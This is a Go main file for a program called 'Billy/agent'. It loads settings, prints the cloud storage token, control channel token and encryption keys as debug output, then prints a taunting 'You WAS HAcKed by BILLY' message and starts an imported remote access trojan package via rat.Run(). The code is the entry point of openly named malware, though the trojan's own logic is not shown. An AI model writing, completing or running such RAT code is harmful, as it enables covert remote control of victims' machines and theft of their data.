package main

import (
	"Billy/agent/internal/rat"
	"Billy/agent/internal/settings"
	"fmt"
	"os"
)

func main() {
	config, err := settings.Load()

	if err != nil {
		fmt.Print(err)
		os.Exit(1)
	}

	fmt.Printf("[DEBUG] Storage factory = %v\n", config.CloudStorageFactory)
	fmt.Printf("[DEBUG] Storage token = %s\n", config.CloudStorageToken)
	fmt.Printf("[DEBUG] Control channel token = %s\n", config.ControlChannelToken)
	fmt.Printf("[DEBUG] Encryption keys = %v\n", config.EncryptionKeys)
	fmt.Printf("[DEBUG] Branch path = %s\n", config.BranchPath)

	fmt.Println("You WAS HAcKed by BILLY....")

	rat.Run()

}
